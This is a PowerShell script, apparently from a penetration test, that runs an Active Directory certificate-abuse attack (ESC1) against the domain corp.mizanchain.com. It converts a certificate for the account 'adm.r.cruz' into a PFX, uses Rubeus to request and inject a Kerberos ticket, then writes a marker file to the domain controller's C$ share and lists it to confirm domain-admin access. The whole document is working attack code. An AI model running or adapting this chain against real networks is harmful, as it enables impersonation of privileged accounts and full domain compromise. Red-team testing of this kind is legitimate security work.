$ErrorActionPreference='Continue'
"=== CERT DETAIL"; & certutil -dump C:\Temp\ad.pem 2>&1 | Select-String -Pattern 'Subject|UPN|Principal|Template|NotAfter|Alternative|adm.r.cruz|EKU|Key Usages' | % { $_.Line }
"=== MERGEPFX"; & certutil -MergePFX C:\Temp\ad.pem C:\Temp\ad.pfx <PFX file password> 2>&1 | Out-String
if(Test-Path C:\Temp\ad.pfx){ "PFX_OK " + (Get-Item C:\Temp\ad.pfx).Length } else { 'NO_PFX' }
"=== ASKTGT"; & C:\Temp\Rubeus.exe asktgt /user:adm.r.cruz /certificate:C:\Temp\ad.pfx /password:<PFX file password> /domain:corp.mizanchain.com /dc:10.10.1.10 /ptt /nowrap 2>&1 | Out-String
"=== KLIST"; klist 2>&1 | Out-String
"=== MARKER"; try{ "ARTEX-ESC1-DA " + (Get-Date -Format o) + " host=" + $env:COMPUTERNAME | Out-File -Encoding ascii \\dc01\C$\Windows\Temp\artex_esc1_marker.txt; "WROTE"; Get-Content \\dc01\C$\Windows\Temp\artex_esc1_marker.txt }catch{ "WRITE_FAIL " + $_.Exception.Message }
"=== DIR"; dir \\dc01\C$ 2>&1 | Select-Object -First 6 | Out-String